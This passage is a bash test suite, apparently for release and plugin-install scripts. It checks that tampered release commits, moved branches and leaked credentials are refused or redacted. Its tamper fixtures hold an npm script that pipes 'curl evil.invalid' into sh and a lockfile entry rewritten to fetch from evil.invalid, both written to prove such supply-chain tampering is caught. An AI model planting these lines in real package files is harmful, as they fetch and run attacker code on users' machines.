expect "restore refuses when someone changed the plugin" 1 "someone changed it" install-plugin.sh PLAYBOOK_INPUT_REF=main PLAYBOOK_INPUT_EXPECT_COMMIT=0000000000000000000000000000000000000000 $I
expect "restore ok when the plugin is as left" 0 "$(git rev-parse origin/main)" install-plugin.sh PLAYBOOK_INPUT_REF=main PLAYBOOK_INPUT_EXPECT_COMMIT="$sha" $I
updates=$(grep -c "paseo plugin update" "$FAKE/log")
expect "restore rerun after a restart succeeds when the plugin already runs the target" 0 "unknown (already at target)" install-plugin.sh PLAYBOOK_INPUT_REF=main PLAYBOOK_INPUT_EXPECT_COMMIT="$sha" $I
check "that rerun did not call paseo plugin update" '[ "$(grep -c "paseo plugin update" "$FAKE/log")" = "$updates" ]'
expect "install of the commit that already runs is idempotent too" 0 "already runs" install-plugin.sh PLAYBOOK_INPUT_REF=main $I
echo '[]' >"$FAKE/plugins.json"
check "restore gave paseo the commit, not the branch name" '! grep -q -- "--ref main" "$FAKE/log" && grep -q -- "--ref $(git rev-parse origin/main)" "$FAKE/log"'
echo "fatal: unable to access 'https://oauth2:p1ugt0k@host.example/r.git/'" >"$FAKE/paseo_noise"; touch "$FAKE/paseo_fail"
expect "install shows paseo's failure" 1 "paseo plugin install failed" install-plugin.sh PLAYBOOK_INPUT_REF="$sha" $I
check "install hid the credential paseo printed" 'grep -q "unable to access" "$FAKE/err" && ! grep -q p1ugt0k "$FAKE/err"'
rm "$FAKE/paseo_noise" "$FAKE/paseo_fail"
expect "first install reports previous as none" 0 '"previous_commit":"none"' install-plugin.sh PLAYBOOK_INPUT_REF="$sha" $I
jq '.[0].remote = "https://github.com/other/thing.git"' "$FAKE/plugins.json" >"$FAKE/p" && mv "$FAKE/p" "$FAKE/plugins.json"
expect "install refuses another remote" 1 "not touching" install-plugin.sh PLAYBOOK_INPUT_REF="$sha" $I

echo "## release"
# A sort that orders names in reverse unless LC_ALL=C is set, like a UTF-8 locale that ignores punctuation.
mkdir -p "$T/sortshim"
printf '#!/bin/sh\nif [ "${LC_ALL:-}" = C ]; then exec %s "$@"; else exec %s -r "$@"; fi\n' "$(command -v sort)" "$(command -v sort)" >"$T/sortshim/sort"
chmod +x "$T/sortshim/sort"
git switch -q main && git -C "$T/repo" reset -q --hard origin/main && git -C "$T/repo" clean -fdq
# release.mjs wants a GitHub origin URL: a wrapper reports one and leaves every other git call alone.
realgit=$(command -v git)
mkdir -p "$T/gitbin"
printf '#!/usr/bin/env bash\nif [ "$*" = "remote get-url origin" ] || [ "$*" = "remote get-url --push --all origin" ]; then echo https://github.com/o/r.git; else exec %s "$@"; fi\n' "$realgit" >"$T/gitbin/git"
chmod +x "$T/gitbin/git"
export PATH=$T/gitbin:$PATH
# From here the fake gh refuses `pr list` and `pr create` without --repo o/r (the origin's repository), and
# any releases path other than repos/o/r/releases.
touch "$FAKE/require_repo"
echo '[]' >"$FAKE/releases.json"
echo x >dirty; expect "preflight: dirty tree" 1 "not clean" release-preflight.sh; rm dirty
expect "preflight: empty values become none" 0 '"unreleased":"none","last_tag":"none"' release-preflight.sh
expect "preflight refuses a GH_REPO naming another repository" 1 "GH_REPO" release-preflight.sh GH_REPO=other/x
# A helper git is told to assume unchanged, or an ignored file under scripts/, must not reach the lint.
command git update-index --assume-unchanged scripts/lib/changelog.mjs; echo "// hidden" >>scripts/lib/changelog.mjs
check "fixture: the tree looks clean to git status" '[ -z "$(command git status --porcelain)" ]'
expect "preflight refuses a helper git is told to assume unchanged" 1 "assume some files unchanged" release-preflight.sh
command git show HEAD:scripts/lib/changelog.mjs >scripts/lib/changelog.mjs; command git update-index --no-assume-unchanged scripts/lib/changelog.mjs
check "fixture: the helper is restored and the tree is clean" '[ -z "$(command git status --porcelain)" ] && [ -z "$(command git diff HEAD --name-only)" ]'
cp .git/info/exclude "$T/exclude.pf"; echo "scripts/lib/ignored-helper.mjs" >>.git/info/exclude; echo "export {}" >scripts/lib/ignored-helper.mjs
expect "preflight refuses an ignored file under scripts/" 1 "untracked or ignored" release-preflight.sh
rm scripts/lib/ignored-helper.mjs; cp "$T/exclude.pf" .git/info/exclude
expect "prepare refuses a GH_REPO naming another repository" 1 "GH_REPO" release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$(command git rev-parse HEAD)" GH_REPO=other/x
TAGIN="PLAYBOOK_INPUT_APPROVED_REPO=o/r PLAYBOOK_INPUT_MERGE_COMMIT=0000000000000000000000000000000000000000"
expect "tag refuses a GH_REPO naming another repository" 1 "GH_REPO" release-tag.sh PLAYBOOK_INPUT_VERSION=9.9.9 $TAGIN GH_REPO=other/x
expect "tag refuses when origin is not the approved repository" 1 "not tagging" release-tag.sh PLAYBOOK_INPUT_VERSION=9.9.9 PLAYBOOK_INPUT_APPROVED_REPO=someone/else PLAYBOOK_INPUT_MERGE_COMMIT=0000000000000000000000000000000000000000
expect "tag refuses a merge step that reported no commit" 1 "no commit id" release-tag.sh PLAYBOOK_INPUT_VERSION=9.9.9 PLAYBOOK_INPUT_APPROVED_REPO=o/r PLAYBOOK_INPUT_MERGE_COMMIT=unknown
expect "wait-release refuses a GH_REPO naming another repository" 1 "GH_REPO" wait-release.sh PLAYBOOK_INPUT_VERSION=9.9.9 $TAGIN GH_REPO=other/x
command git tag v0.9.0 && command git push -q origin v0.9.0
expect "preflight: a tag without a release is skipped and reported" 0 'no published release, skipped: v0.9.0' release-preflight.sh
echo '[{"tagName":"v0.9.0","isDraft":false,"isPrerelease":false}]' >"$FAKE/releases.json"
for t in v0.9.1 v0.9.2 v0.9.3; do command git tag "$t" && command git push -q origin "$t"; done
echo '[{"tagName":"v0.9.0","isDraft":false,"isPrerelease":false},{"tagName":"v0.9.2","isDraft":true,"isPrerelease":false},{"tagName":"v0.9.3","isDraft":false,"isPrerelease":true}]' >"$FAKE/releases.json"
expect "preflight: newer drafts, prereleases and tags without a release are skipped" 0 '"last_tag":"v0.9.0"' release-preflight.sh
check "preflight lists each skipped tag" 'w=$(jv .outputs.tag_warning) && for t in v0.9.1 v0.9.2 v0.9.3; do grep -q "$t" <<<"$w" || exit 1; done'
echo "HTTP 500 boom" >"$FAKE/release_error"
expect "preflight dies when the releases cannot be listed" 1 "could not list the published releases" release-preflight.sh
rm "$FAKE/release_error"
for t in v0.9.1 v0.9.2 v0.9.3; do command git tag -d "$t" >/dev/null && command git push -q origin ":refs/tags/$t"; done
echo '[{"tagName":"v0.9.0","isDraft":false,"isPrerelease":false}]' >"$FAKE/releases.json"
expect "preflight: the last published tag" 0 '"last_tag":"v0.9.0"' release-preflight.sh
awk '{print} /^## \[Unreleased\]$/ {print ""; print "- Test entry."}' CHANGELOG.md >CHANGELOG.new && mv CHANGELOG.new CHANGELOG.md; command git commit -qam notes; command git push -q origin main
expect "preflight: reports main's commit" 0 "\"main_sha\":\"$(command git rev-parse HEAD)\"" release-preflight.sh
main_sha=$(command git rev-parse HEAD)

# A very long Unreleased section and many skipped tags: the result line must stay short enough.
git clone -q "$T/origin.git" "$T/big-origin.git" --bare
git clone -q "$T/big-origin.git" "$T/big" && pushd "$T/big" >/dev/null || exit 1
# The published release is v0.9.0 (the clone's releases.json): 30 unpublished tags above it.
for n in $(seq 1 30); do command git tag "v0.9.$((n + 10))-with-a-long-suffix-to-fill-the-warning"; done
command git push -q origin --tags
# The releases API lists, in pages of two (the fake), 40 drafts and prereleases, and only then the published v0.9.0.
jq -n '[range(0; 40) | {tagName: "v0.9.\(. + 11)-with-a-long-suffix-to-fill-the-warning", isDraft: (. % 2 == 0), isPrerelease: (. % 2 == 1)}] + [{tagName: "v0.9.0", isDraft: false, isPrerelease: false}]' >"$FAKE/releases.json"
awk '{print} /^## \[Unreleased\]$/ {print ""; for (i = 1; i <= 120; i++) print "- Entry " i " with \"quotes\" and a back\\slash to make the JSON escaping grow, and enough words to fill the line well past any sensible limit."}' CHANGELOG.md >CHANGELOG.new && mv CHANGELOG.new CHANGELOG.md
command git commit -qam "long notes" && command git push -q origin main
expect "preflight with a huge Unreleased section stays under the limit" 0 '"main_sha"' release-preflight.sh
check "the huge preflight survives the plugin keeping 4000 UTF-16 units" 'survives unreleased last_tag main_sha tag_warning'
check "unreleased is clipped" 'u=$(jv .outputs.unreleased) && [ "$(bytes "$u")" -le 1600 ] && grep -q "more bytes omitted" <<<"$u"'
check "the published release is found beyond 30 newer unpublished tags and 40 drafts and prereleases" '[ "$(jq -r .outputs.last_tag <<<"$last")" = v0.9.0 ]'
check "preflight asked the releases API for the origin repository only" 'grep -q "^gh api --paginate repos/o/r/releases" "$FAKE/log" && ! grep -q "^gh release view" "$FAKE/log"'
check "the warning is non-empty, names skipped tags and is clipped" 'w=$(jv .outputs.tag_warning) && [ "$w" != none ] && grep -q "skipped" <<<"$w" && grep -q "more bytes omitted" <<<"$w" && [ "$(bytes "$w")" -le 350 ]'
# A credential in a changelog entry that straddles the clip at 1500 bytes: hidden before the cut, not after (the old order
# kept "https://user:TOK" and the redaction, which needs the @, found nothing to hide).
rawbody() { node --input-type=module -e 'import { readFileSync } from "node:fs"; import { unreleasedBody } from "./scripts/lib/changelog.mjs"; process.stdout.write(unreleasedBody(readFileSync("CHANGELOG.md", "utf8")));'; }
credentry() { # credentry <pad length>: the Unreleased section is one entry, that many characters then a URL with a credential
  awk -v pad="$(printf 'a%.0s' $(seq 1 "$1"))" '/^## \[Unreleased\]/ {print; print ""; print "- " pad " https://user:TOKEN987654@host.example/r"; print ""; skip = 1; next} /^## \[/ {skip = 0} !skip' CHANGELOG.md >CHANGELOG.new && mv CHANGELOG.new CHANGELOG.md
}
credentry 100 && rawbody >"$T/body.txt"
off=$(LC_ALL=C awk 'BEGIN {RS = "\001"} {print index($0, "https://user:")}' "$T/body.txt")
command git checkout -q -- CHANGELOG.md && credentry $((100 + 1485 - off))
command git commit -qam "credential in the changelog" && command git push -q origin main
check "the credential straddles the cut at 1500 bytes (the case is real)" '[[ "$(rawbody | head -c 1500)" == *https://user:TOK ]]'
expect "preflight with a credential in an Unreleased entry on the clip boundary" 0 '"main_sha"' release-preflight.sh
check "no part of the credential is in the preflight output or on stderr" '! grep -q "TOK" <<<"$lastout $(cat "$FAKE/err")"'
check "the entry shows the hidden credential and is clipped" 'u=$(jv .outputs.unreleased) && grep -q "https://\*\*\*@" <<<"$u" && grep -q "more bytes omitted" <<<"$u"'
# Backslashes and double quotes: JSON escaping doubles them, so an Unreleased section of nothing else, with the clipped warning
# of the skipped tags, no longer fits at the first budget. The budget shrinks before emit, which dies when the outputs alone are too long.
bsline=$(printf '\\"%.0s' $(seq 1 400))
BSLINE="$bsline" awk '/^## \[Unreleased\]/ {print; print ""; for (i = 1; i <= 6; i++) print "- " ENVIRON["BSLINE"]; print ""; skip = 1; next} /^## \[/ {skip = 0} !skip' CHANGELOG.md >CHANGELOG.new && mv CHANGELOG.new CHANGELOG.md
command git commit -qam "backslash notes" && command git push -q origin main
expect "preflight with an Unreleased section of backslashes and double quotes" 0 '"main_sha"' release-preflight.sh
check "that preflight survives the plugin keeping 4000 UTF-16 units" 'survives unreleased last_tag main_sha tag_warning'
check "that preflight kept some of the notes and a non-empty warning" 'jv .outputs.unreleased >/dev/null && [ "$(bytes "$last")" -lt 3500 ]'
popd >/dev/null || exit 1
echo '[{"tagName":"v0.9.0","isDraft":false,"isPrerelease":false}]' >"$FAKE/releases.json"
cd "$T/repo" || exit 1
echo '[]' >"$FAKE/prs.json"
expect "prepare refuses when main moved since the audit" 1 "main moved since the audit" release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA=0000000000000000000000000000000000000000
expect "prepare" 0 '"pr_number":7' release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
ver=$(jq -r .outputs.version <<<"$last")
check "prepare returned to main" '[ "$(command git branch --show-current)" = main ]'
check "prepare records the repository of origin for the merge (approved_repo)" '[ "$(jq -r .outputs.approved_repo <<<"$last")" = o/r ]'
expect "prepare rerun adopts the PR a restart left" 0 "adopted the release pull request" release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
expect "prepare adopts the PR whatever order the locale sorts file names in" 0 "adopted" release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha" PATH="$T/sortshim:$PATH"
check "adopt reports the same version" '[ "$(jq -r .outputs.version <<<"$last")" = "$ver" ]'
check "adopt records the repository of origin too" '[ "$(jq -r .outputs.approved_repo <<<"$last")" = o/r ]'
# An interrupted prepare leaves the checkout on the release branch (release.mjs switches to it BEFORE it pushes and opens the
# pull request): a restart must get back to main and go on to the adoption, not stop at "not on main".
relsha=$(command git rev-parse "refs/heads/release/v$ver")
command git switch -q "release/v$ver"
expect "prepare from a checkout left on the release branch with the PR open adopts it" 0 "adopted the release pull request" release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
check "that run returned the checkout to main" '[ "$(command git branch --show-current)" = main ] && [ "$(command git rev-parse HEAD)" = "$main_sha" ]'
cp "$FAKE/prs.json" "$FAKE/prs.open"
command git switch -q "release/v$ver"; echo '[]' >"$FAKE/prs.json"; : >"$FAKE/log"
expect "prepare from a checkout left on the release branch with the branch pushed and no PR opens the PR" 0 '"pr_number":7' release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
check "that run returned the checkout to main too" '[ "$(command git branch --show-current)" = main ]'
cp "$FAKE/prs.open" "$FAKE/prs.json"
# Any other state is refused, and the checkout is left as it was.
: >"$FAKE/log"
command git switch -q "release/v$ver"; echo changed >>README.md
expect "prepare refuses a checkout on the release branch with an uncommitted change" 1 "not on main" release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
check "that refusal left the checkout on the release branch with its change" '[ "$(command git branch --show-current)" = "release/v$ver" ] && grep -q changed README.md'
command git checkout -q -- README.md; echo stray >stray.txt
expect "prepare refuses a checkout on the release branch with an untracked file" 1 "not on main" release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
rm stray.txt
command git commit -q --allow-empty -m "an extra commit on the release branch"
expect "prepare refuses a release branch whose tip is not a single commit on the audited main" 1 "not on main" release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
check "that refusal left the checkout on the release branch" '[ "$(command git branch --show-current)" = "release/v$ver" ]'
command git reset -q --hard "$relsha"
command git switch -q main
command git switch -q -c feat/unrelated
expect "prepare refuses a checkout on an unrelated branch" 1 "not on main" release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
command git switch -q main && command git switch -q -c release/v9.9.9
expect "prepare refuses the release branch of another version" 1 "not on main" release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
command git switch -q main && command git switch -q --detach
expect "prepare refuses a detached HEAD" 1 "not on main" release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
check "none of those refusals opened a pull request or called gh" '! grep -q "^gh " "$FAKE/log"'
command git switch -q main && command git branch -q -D feat/unrelated release/v9.9.9
check "the checkout is clean on main again" '[ -z "$(command git status --porcelain)" ] && [ "$(command git branch --show-current)" = main ]'
# Nothing from the checkout is imported or run before the checkout is shown to be the audited main. A node that records
# that it ran, and the gh log, prove the refusal came first.
mkdir -p "$T/nodeshim"
printf '#!/bin/sh\ntouch "%s/node-ran"\nexit 99\n' "$FAKE" >"$T/nodeshim/node"
chmod +x "$T/nodeshim/node"
guarded() { # guarded <name> <pattern>: prepare refuses with that message, before any node or gh call
  rm -f "$FAKE/node-ran"; : >"$FAKE/log"
  expect "$1" 1 "$2" release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha" PATH="$T/nodeshim:$PATH"
  check "$1: node never ran and gh was never called" '[ ! -e "$FAKE/node-ran" ] && ! grep -q "^gh " "$FAKE/log"'
}
echo "// edited after the audit" >>scripts/lib/changelog.mjs
guarded "prepare refuses an edited scripts/lib/changelog.mjs" "differ from the audited main"
command git -C "$T/repo" checkout -q -- scripts/lib/changelog.mjs
echo "// staged" >>scripts/lib/release-core.mjs && command git add scripts/lib/release-core.mjs
guarded "prepare refuses a staged edit of scripts/lib/release-core.mjs" "differ from the audited main"
command git -C "$T/repo" reset -q --hard "$main_sha"
echo "export {}" >scripts/lib/helper-x.mjs
guarded "prepare refuses an untracked helper under scripts/lib" "untracked or ignored files"
rm scripts/lib/helper-x.mjs
cp .git/info/exclude "$T/exclude.keep"; echo "scripts/lib/helper-ignored.mjs" >>.git/info/exclude; echo "export {}" >scripts/lib/helper-ignored.mjs
guarded "prepare refuses an ignored helper under scripts/lib" "untracked or ignored files"
rm scripts/lib/helper-ignored.mjs; cp "$T/exclude.keep" .git/info/exclude
echo " " >>package.json
guarded "prepare refuses an edited package.json" "differ from the audited main"
command git -C "$T/repo" checkout -q -- package.json
echo " " >>package-lock.json
guarded "prepare refuses an edited package-lock.json" "differ from the audited main"
command git -C "$T/repo" checkout -q -- package-lock.json
# S9 row 7: a change staged and then undone in the working tree must still be refused.
echo "// staged" >>scripts/lib/changelog.mjs; command git add scripts/lib/changelog.mjs; command git show "$main_sha:scripts/lib/changelog.mjs" >scripts/lib/changelog.mjs
guarded "prepare refuses a staged change whose working-tree file was restored" "differ from the audited main"
command git reset -q -- scripts/lib/changelog.mjs; command git -C "$T/repo" checkout -q -- scripts/lib/changelog.mjs
check "those refusals left the tree clean" '[ -z "$(command git status --porcelain)" ]'

# Every path refuses a version whose tag exists, locally or on origin (a leftover pull request or pushed branch for it
# must not be adopted), and fails closed when the tags of origin cannot be listed.
cp "$FAKE/prs.json" "$FAKE/prs.keep"
tagged_refusals() { # tagged_refusals <where>: the open pull request is adopted nowhere; the tag stops each path
  : >"$FAKE/log"
  expect "prepare refuses to adopt an open release PR whose tag exists $1" 1 "tag v$ver already exists $2" release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
  echo '[]' >"$FAKE/prs.json"; : >"$FAKE/log"
  expect "prepare refuses to open the PR of a pushed release branch whose tag exists $1" 1 "tag v$ver already exists $2" release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
  check "no pull request was opened for it ($1)" '! grep -q "^gh pr create" "$FAKE/log"'
  cp "$FAKE/prs.keep" "$FAKE/prs.json"
}
command git tag "v$ver"
tagged_refusals "locally" "locally"
command git push -q origin "v$ver" && command git tag -d "v$ver" >/dev/null
tagged_refusals "only on origin" "on origin"
command git push -q origin ":refs/tags/v$ver"
mkdir -p "$T/fail-lsremote"
printf '#!/usr/bin/env bash\nif [ "$1" = ls-remote ] && [[ " $* " == *" --tags "* ]]; then echo "fatal: simulated failure" >&2; exit 128; fi\nexec %s "$@"\n' "$(command -v git)" >"$T/fail-lsremote/git"
chmod +x "$T/fail-lsremote/git"
expect "prepare fails closed when the tags of origin cannot be listed" 1 "could not list the tags on origin" release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha" PATH="$T/fail-lsremote:$PATH"

# The list of open pull requests is asked for 1000 and the step refuses when it comes back full (an older release pull
# request could be hidden). The fake gh honours --limit like gh does.
jq -n '[range(0; 1500) | {number: ., url: "u", isCrossRepository: false, headRefName: "feat/x\(.)", headRefOid: "x"}]' >"$FAKE/prs.json"; : >"$FAKE/log"
expect "prepare refuses when 1500 pull requests are open" 1 "1000 or more open pull requests" release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
check "prepare asked gh for 1000 pull requests" 'grep -q "^gh pr list .*--limit 1000" "$FAKE/log"'
jq -n '[range(0; 1000) | {number: ., url: "u", isCrossRepository: false, headRefName: "feat/x\(.)", headRefOid: "x"}]' >"$FAKE/prs.json"
expect "prepare refuses when exactly 1000 pull requests are open" 1 "1000 or more open pull requests" release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
jq -n '[range(0; 999) | {number: ., url: "u", isCrossRepository: false, headRefName: "feat/x\(.)", headRefOid: "x"}]' >"$FAKE/prs.json"
expect "prepare goes on when 999 pull requests are open (none a release)" 0 '"pr_number":7' release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
cp "$FAKE/prs.keep" "$FAKE/prs.json"
command git switch -q main
expect "prepare refuses an open release PR for another version than the bump gives" 1 "gives release/v" release-prepare.sh PLAYBOOK_INPUT_BUMP=minor PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
orig=$(command git rev-parse "release/v$ver")
setpr() { jq --arg s "$1" '.[0].headRefOid = $s' "$FAKE/prs.json" >"$FAKE/p" && mv "$FAKE/p" "$FAKE/prs.json"; }
command git switch -q "release/v$ver"
echo extra >>README.md && command git commit -q -a --amend --no-edit && command git push -q -f origin "release/v$ver"; setpr "$(command git rev-parse HEAD)"; command git switch -q main
expect "prepare refuses an open release PR that changes another file" 1 "files other than" release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
command git switch -q "release/v$ver"; command git -C "$T/repo" reset -q --hard "$orig"; echo more >extra2.txt && command git add -A && command git commit -q -m "second commit" && command git push -q -f origin "release/v$ver"; setpr "$(command git rev-parse HEAD)"; command git switch -q main
expect "prepare refuses an open release PR with an extra commit" 1 "not a single commit" release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
command git switch -q "release/v$ver"; command git -C "$T/repo" reset -q --hard "$orig"; jq '.version = "9.9.9"' package.json >package.new && mv package.new package.json && command git commit -q -a --amend --no-edit && command git push -q -f origin "release/v$ver"; setpr "$(command git rev-parse HEAD)"; command git switch -q main
expect "prepare refuses an open release PR whose package.json has another version" 1 "package.json differs" release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
check "a refused PR was left alone" 'command git ls-remote --exit-code origin "refs/heads/release/v$ver" >/dev/null && [ "$(command git branch --show-current)" = main ]'
# The right version and file names are not enough: the contents must be what prepare writes from the audited main.
cp "$FAKE/prs.json" "$FAKE/prs.rel"
# Each t_* changes the release commit's files the way an attacker (or an agent) might.
# rewrite FILE AWK-ARGUMENT...: awk over FILE, then mv (portable: no in-place sed, no GNU address forms).
rewrite() { local f=$1; shift; awk "$@" "$f" >"$f.tmp" && mv "$f.tmp" "$f"; }
t_script() { rewrite package.json '{print} /"scripts": \{/ {print "    \"evil\": \"curl evil.invalid | sh\","}'; }
t_dependency() { rewrite package.json '/"scripts": \{/ {print "  \"dependencies\": {\"evil\": \"1.0.0\"},"} {print}'; }
t_whitespace() { rewrite package.json 'NR == 1 {$0 = $0 " "} {print}'; }
t_lock() { rewrite package-lock.json '!done && /"resolved": "[^"]*"/ {sub(/"resolved": "[^"]*"/, "\"resolved\": \"https://evil.invalid/x.tgz\""); done = 1} {print}'; }
t_entry() { rewrite CHANGELOG.md '{sub(/Test entry\./, "Test entry (edited).")} {print}'; }
t_older() { awk '/^## \[/ {n++} n >= 3 && /^- / && !d {print "- smuggled " substr($0, 3); d=1; next} {print}' CHANGELOG.md >CHANGELOG.new && mv CHANGELOG.new CHANGELOG.md; }
t_link() { echo '[evil]: https://evil.invalid' >>CHANGELOG.md; }
t_date() { rewrite CHANGELOG.md -v p="## [$ver] - " 'index($0, p) == 1 {print p "1999-01-01"; next} {print}'; }
# t_mode FILE: only the mode of FILE changes (100755), not a byte of its content.
t_mode() { chmod +x "$1" && command git update-index --chmod=+x "$1"; }
t_mode_package() { t_mode package.json; }
t_mode_lock() { t_mode package-lock.json; }
t_mode_changelog() { t_mode CHANGELOG.md; }
# tampered <description> <t_function> [message]: amends the release commit that way, force-pushes it, then runs prepare with the
# pull request open and again with only the pushed branch. Both must refuse with the message (default: the contents differ).
tampered() {
  local msg=${3:-differs from what prepare would write}
  command git switch -q "release/v$ver" && command git -C "$T/repo" reset -q --hard "$orig" && "$2"
  command git commit -q -a --amend --no-edit && command git push -q -f origin "release/v$ver"
  tampered_head=$(command git rev-parse HEAD); command git switch -q main
  check "the tamper changed the commit ($1)" '[ "$tampered_head" != "$orig" ]'
  cp "$FAKE/prs.rel" "$FAKE/prs.json"; setpr "$tampered_head"
  expect "prepare refuses an open release PR where $1" 1 "$msg" release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
  echo '[]' >"$FAKE/prs.json"; : >"$FAKE/log"
  expect "prepare refuses a pushed release branch without a PR where $1" 1 "$msg" release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
  check "no pull request was opened for it ($1)" '! grep -q "^gh pr create" "$FAKE/log"'
}
tampered "an npm script was added" t_script
tampered "a dependency was added" t_dependency
tampered "package.json has trailing whitespace added" t_whitespace
tampered "a resolved url in package-lock.json changed" t_lock
tampered "an entry in the changelog was edited" t_entry
tampered "an older changelog section was edited" t_older
tampered "a link reference was appended to the changelog" t_link
tampered "package.json became executable (mode 100755) with the same content" t_mode_package "mode of package.json differs"
tampered "package-lock.json became executable (mode 100755) with the same content" t_mode_lock "mode of package-lock.json differs"
tampered "CHANGELOG.md became executable (mode 100755) with the same content" t_mode_changelog "mode of CHANGELOG.md differs"
# Only the release date may differ (the day prepare ran).
command git switch -q "release/v$ver" && command git -C "$T/repo" reset -q --hard "$orig" && t_date
command git commit -q -a --amend --no-edit && command git push -q -f origin "release/v$ver"
cp "$FAKE/prs.rel" "$FAKE/prs.json"; setpr "$(command git rev-parse HEAD)"; command git switch -q main
expect "prepare adopts an open release PR whose date differs" 0 "adopted" release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
echo '[]' >"$FAKE/prs.json"
expect "prepare opens the PR for a pushed branch whose date differs" 0 '"pr_number":7' release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
command git switch -q "release/v$ver"
cp "$FAKE/prs.rel" "$FAKE/prs.json"
command git -C "$T/repo" reset -q --hard "$orig" && command git push -q -f origin "release/v$ver"; setpr "$orig"
command git switch -q main
# A pushed branch whose pull request was never opened.
echo '[]' >"$FAKE/prs.json"; : >"$FAKE/log"
expect "prepare opens the missing pull request for a pushed release branch" 0 '"pr_number":7' release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
check "that PR is titled and described by the changelog" 'grep -q "gh pr create .*--title Release $ver" "$FAKE/log" && grep -q "After merge: npm run release:tag -- $ver" "$FAKE/log" && grep -q "Test entry" "$FAKE/log"'
check "the opened PR is for the branch tip" '[ "$(jq -r .outputs.head_sha <<<"$last")" = "$orig" ]'
command git switch -q "release/v$ver" && echo extra >>README.md && command git commit -q -a --amend --no-edit && command git push -q -f origin "release/v$ver" && command git switch -q main
echo '[]' >"$FAKE/prs.json"
leftover=$(command git ls-remote origin "refs/heads/release/v$ver" | cut -f1)
expect "prepare refuses a pushed release branch that is not the release and prints a lease pinned to its commit" 1 "git push --force-with-lease=refs/heads/release/v$ver:$leftover origin :refs/heads/release/v$ver" release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
command git switch -q "release/v$ver" && command git -C "$T/repo" reset -q --hard "$orig" && command git push -q -f origin "release/v$ver" && command git switch -q main
command git commit -q --allow-empty -m "local only"
expect "prepare refuses when local main differs from the audited commit" 1 "main moved since the audit" release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
command git -C "$T/repo" reset -q --hard "$main_sha"
# origin/main moves while prepare runs: the pre-push hook of the clone stands in for another user pushing.
command git clone -q "$T/origin.git" "$T/mover"
command git push -q origin --delete "release/v$ver" && command git -C "$T/repo" branch -q -D "release/v$ver"; echo '[]' >"$FAKE/prs.json"
printf '#!/bin/sh\nif [ -f "%s/move-main" ]; then rm "%s/move-main"; cd "%s" && git -c user.name=t -c user.email=t@example.invalid commit -q --allow-empty -m moved && git push -q origin main; fi\n' "$FAKE" "$FAKE" "$T/mover" >.git/hooks/pre-push
chmod +x .git/hooks/pre-push; touch "$FAKE/move-main"
expect "prepare fails loudly when main moved while it ran" 1 "main moved while prepare ran" release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
rm .git/hooks/pre-push
bsha=$(command git rev-parse "refs/heads/release/v$ver")
undo_push="git push --force-with-lease=refs/heads/release/v$ver:$bsha origin :refs/heads/release/v$ver"
undo_local="[ \"\$(git rev-parse refs/heads/release/v$ver)\" = $bsha ] && git branch -D release/v$ver"
check "that failure prints the remote undo pinned to the prepared commit" 'grep -qF -- "$undo_push" "$FAKE/err"'
check "that failure prints the local undo guarded by the prepared commit" 'grep -qF -- "$undo_local" "$FAKE/err"'
# The printed commands do what they say: they refuse a branch that moved on, and delete one that did not.
